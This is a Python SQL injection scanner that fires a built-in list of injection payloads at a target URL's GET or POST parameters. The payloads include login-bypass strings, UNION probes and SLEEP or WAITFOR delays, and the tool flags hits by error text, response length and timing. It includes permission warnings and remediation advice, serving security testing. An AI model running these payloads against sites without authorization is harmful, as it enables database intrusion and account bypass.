#!/usr/bin/env python3
"""
SQL Injection Vulnerability Scanner
Tests web applications for SQL injection vulnerabilities using various payloads.

Author: Security Tools
License: MIT
"""

import requests
import argparse
import urllib.parse
from colorama import Fore, Style, init
import json
import time

init(autoreset=True)

class SQLInjectionScanner:
    def __init__(self, url, verbose=False):
        self.url = url
        self.verbose = verbose
        self.vulnerabilities = []

        # Common SQL injection payloads
        self.payloads = [
            "' OR '1'='1",
            "' OR '1'='1' --",
            "' OR '1'='1' /*",
            "admin' --",
            "admin' #",
            "admin'/*",
            "' or 1=1--",
            "' or 1=1#",
            "' or 1=1/*",
            "') or '1'='1--",
            "') or ('1'='1--",
            "1' ORDER BY 1--+",
            "1' ORDER BY 2--+",
            "1' ORDER BY 3--+",
            "1' UNION SELECT NULL--",
            "1' UNION SELECT NULL,NULL--",
            "1' UNION SELECT NULL,NULL,NULL--",
            "' AND 1=0 UNION ALL SELECT 'admin', '81dc9bdb52d04dc20036dbd8313ed055",
            "1' AND '1'='1",
            "1' AND '1'='2",
            "' WAITFOR DELAY '0:0:5'--",
            "'; WAITFOR DELAY '0:0:5'--",
            "1'; SELECT SLEEP(5)--",
            "1; SELECT SLEEP(5)--"
        ]

        # Error-based SQL signatures
        self.error_signatures = [
            "you have an error in your sql syntax",
            "warning: mysql",
            "unclosed quotation mark after the character string",
            "quoted string not properly terminated",
            "sql syntax",
            "mysql_fetch",
            "mysql_num_rows",
            "pg_query",
            "postgresql",
            "odbc_exec",
            "sqlite_query",
            "syntax error",
            "database error",
            "warning: pg_",
            "valid mysql result",
            "sqlstate",
            "db2_query",
            "ingres_",
            "oracleerror",
            "microsoft ole db provider for sql server"
        ]

    def test_url(self, test_url, payload):
        """Test URL with SQL injection payload"""
        try:
            response = requests.get(test_url, timeout=10)
            return response
        except requests.RequestException as e:
            if self.verbose:
                print(f"{Fore.RED}[!] Request error: {e}")
            return None

    def check_error_based(self, response_text):
        """Check for error-based SQL injection"""
        response_lower = response_text.lower()
        for signature in self.error_signatures:
            if signature in response_lower:
                return True, signature
        return False, None

    def check_boolean_based(self, original_response, test_response):
        """Check for boolean-based SQL injection"""
        # Compare response lengths
        len_diff = abs(len(original_response.text) - len(test_response.text))

        # Significant difference in response size indicates vulnerability
        if len_diff > 100:
            return True
        return False

    def check_time_based(self, start_time, end_time):
        """Check for time-based SQL injection"""
        elapsed = end_time - start_time
        # If response took more than 4 seconds, likely vulnerable to time-based injection
        if elapsed > 4:
            return True
        return False

    def scan_get_parameters(self):
        """Scan GET parameters for SQL injection"""
        parsed_url = urllib.parse.urlparse(self.url)
        params = urllib.parse.parse_qs(parsed_url.query)

        if not params:
            print(f"{Fore.YELLOW}[!] No GET parameters found in URL")
            return

        print(f"{Fore.CYAN}[*] Testing GET parameters: {list(params.keys())}")

        # Get original response
        original_response = requests.get(self.url, timeout=10)

        for param_name in params:
            print(f"\n{Fore.CYAN}[*] Testing parameter: {param_name}")

            for payload in self.payloads:
                # Create test URL with payload
                test_params = params.copy()
                test_params[param_name] = [payload]

                test_query = urllib.parse.urlencode(test_params, doseq=True)
                test_url = f"{parsed_url.scheme}://{parsed_url.netloc}{parsed_url.path}?{test_query}"

                if self.verbose:
                    print(f"{Fore.YELLOW}[*] Testing payload: {payload}")

                # Test for time-based injection
                start_time = time.time()
                test_response = self.test_url(test_url, payload)
                end_time = time.time()

                if test_response is None:
                    continue

                # Check for error-based injection
                is_error_based, signature = self.check_error_based(test_response.text)
                if is_error_based:
                    vuln = {
                        'type': 'Error-based SQL Injection',
                        'parameter': param_name,
                        'payload': payload,
                        'signature': signature,
                        'url': test_url
                    }
                    self.vulnerabilities.append(vuln)
                    print(f"{Fore.RED}[+] VULNERABLE! Error-based SQL Injection found")
                    print(f"    Parameter: {param_name}")
                    print(f"    Payload: {payload}")
                    print(f"    Signature: {signature}")
                    continue

                # Check for boolean-based injection
                if self.check_boolean_based(original_response, test_response):
                    vuln = {
                        'type': 'Boolean-based SQL Injection',
                        'parameter': param_name,
                        'payload': payload,
                        'url': test_url
                    }
                    self.vulnerabilities.append(vuln)
                    print(f"{Fore.RED}[+] VULNERABLE! Boolean-based SQL Injection found")
                    print(f"    Parameter: {param_name}")
                    print(f"    Payload: {payload}")
                    continue

                # Check for time-based injection
                if self.check_time_based(start_time, end_time):
                    vuln = {
                        'type': 'Time-based SQL Injection',
                        'parameter': param_name,
                        'payload': payload,
                        'delay': round(end_time - start_time, 2),
                        'url': test_url
                    }
                    self.vulnerabilities.append(vuln)
                    print(f"{Fore.RED}[+] VULNERABLE! Time-based SQL Injection found")
                    print(f"    Parameter: {param_name}")
                    print(f"    Payload: {payload}")
                    print(f"    Delay: {round(end_time - start_time, 2)}s")
                    continue

    def scan_post_parameters(self, post_params):
        """Scan POST parameters for SQL injection"""
        print(f"{Fore.CYAN}[*] Testing POST parameters")

        # Get original response
        try:
            original_response = requests.post(self.url, data=post_params, timeout=10)
        except requests.RequestException as e:
            print(f"{Fore.RED}[!] Error getting original response: {e}")
            return

        for param_name in post_params:
            print(f"\n{Fore.CYAN}[*] Testing parameter: {param_name}")

            for payload in self.payloads:
                test_params = post_params.copy()
                test_params[param_name] = payload

                if self.verbose:
                    print(f"{Fore.YELLOW}[*] Testing payload: {payload}")

                try:
                    start_time = time.time()
                    test_response = requests.post(self.url, data=test_params, timeout=10)
                    end_time = time.time()

                    # Check for error-based injection
                    is_error_based, signature = self.check_error_based(test_response.text)
                    if is_error_based:
                        vuln = {
                            'type': 'Error-based SQL Injection',
                            'parameter': param_name,
                            'payload': payload,
                            'signature': signature,
                            'method': 'POST'
                        }
                        self.vulnerabilities.append(vuln)
                        print(f"{Fore.RED}[+] VULNERABLE! Error-based SQL Injection found")
                        print(f"    Parameter: {param_name}")
                        print(f"    Payload: {payload}")
                        print(f"    Signature: {signature}")
                        continue

                    # Check for boolean-based injection
                    if self.check_boolean_based(original_response, test_response):
                        vuln = {
                            'type': 'Boolean-based SQL Injection',
                            'parameter': param_name,
                            'payload': payload,
                            'method': 'POST'
                        }
                        self.vulnerabilities.append(vuln)
                        print(f"{Fore.RED}[+] VULNERABLE! Boolean-based SQL Injection found")
                        print(f"    Parameter: {param_name}")
                        print(f"    Payload: {payload}")
                        continue

                    # Check for time-based injection
                    if self.check_time_based(start_time, end_time):
                        vuln = {
                            'type': 'Time-based SQL Injection',
                            'parameter': param_name,
                            'payload': payload,
                            'delay': round(end_time - start_time, 2),
                            'method': 'POST'
                        }
                        self.vulnerabilities.append(vuln)
                        print(f"{Fore.RED}[+] VULNERABLE! Time-based SQL Injection found")
                        print(f"    Parameter: {param_name}")
                        print(f"    Payload: {payload}")
                        print(f"    Delay: {round(end_time - start_time, 2)}s")
                        continue

                except requests.RequestException as e:
                    if self.verbose:
                        print(f"{Fore.RED}[!] Request error: {e}")

    def generate_report(self, output_file=None):
        """Generate vulnerability report"""
        print(f"\n{'='*70}")
        print(f"{Fore.CYAN}SQL Injection Scan Report")
        print(f"{'='*70}\n")

        print(f"Target URL: {self.url}")
        print(f"Total Vulnerabilities Found: {len(self.vulnerabilities)}\n")

        if self.vulnerabilities:
            print(f"{Fore.RED}[!] VULNERABILITIES DETECTED:\n")

            for i, vuln in enumerate(self.vulnerabilities, 1):
                print(f"{i}. {vuln['type']}")
                print(f"   Parameter: {vuln['parameter']}")
                print(f"   Payload: {vuln['payload']}")
                if 'signature' in vuln:
                    print(f"   Error Signature: {vuln['signature']}")
                if 'delay' in vuln:
                    print(f"   Delay: {vuln['delay']}s")
                print()

            print(f"{Fore.YELLOW}[!] Recommendations:")
            print("   - Use parameterized queries (prepared statements)")
            print("   - Implement input validation and sanitization")
            print("   - Use ORM frameworks with built-in protection")
            print("   - Apply principle of least privilege to database accounts")
            print("   - Implement web application firewall (WAF)")
        else:
            print(f"{Fore.GREEN}[+] No SQL injection vulnerabilities detected")

        print(f"\n{'='*70}\n")

        if output_file:
            with open(output_file, 'w') as f:
                json.dump({
                    'target': self.url,
                    'total_vulnerabilities': len(self.vulnerabilities),
                    'vulnerabilities': self.vulnerabilities
                }, f, indent=4)
            print(f"[*] Report saved to {output_file}")


def main():
    parser = argparse.ArgumentParser(
        description="SQL Injection Vulnerability Scanner",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  python3 sql_scanner.py -u "http://example.com/page.php?id=1"
  python3 sql_scanner.py -u "http://example.com/login.php" -m POST -d "username=admin&password=pass"
  python3 sql_scanner.py -u "http://example.com/search?q=test" -v -o report.json

Note: Only use this tool on applications you have permission to test!
        """
    )

    parser.add_argument('-u', '--url', required=True, help='Target URL to scan')
    parser.add_argument('-m', '--method', default='GET', choices=['GET', 'POST'],
                       help='HTTP method (default: GET)')
    parser.add_argument('-d', '--data', help='POST data (format: param1=value1&param2=value2)')
    parser.add_argument('-v', '--verbose', action='store_true', help='Verbose output')
    parser.add_argument('-o', '--output', help='Save report to JSON file')

    args = parser.parse_args()

    print(f"{Fore.CYAN}{'='*70}")
    print(f"{Fore.CYAN}SQL Injection Vulnerability Scanner")
    print(f"{Fore.CYAN}{'='*70}\n")
    print(f"{Fore.YELLOW}[!] WARNING: Only use on applications you have permission to test!")
    print(f"{Fore.YELLOW}[!] Unauthorized testing is illegal!\n")

    scanner = SQLInjectionScanner(args.url, verbose=args.verbose)

    if args.method == 'GET':
        scanner.scan_get_parameters()
    else:
        if not args.data:
            print(f"{Fore.RED}[!] POST data required for POST method (-d flag)")
            return

        # Parse POST parameters
        post_params = {}
        for param in args.data.split('&'):
            if '=' in param:
                key, value = param.split('=', 1)
                post_params[key] = value

        scanner.scan_post_parameters(post_params)

    scanner.generate_report(output_file=args.output)


if __name__ == "__main__":
    main()
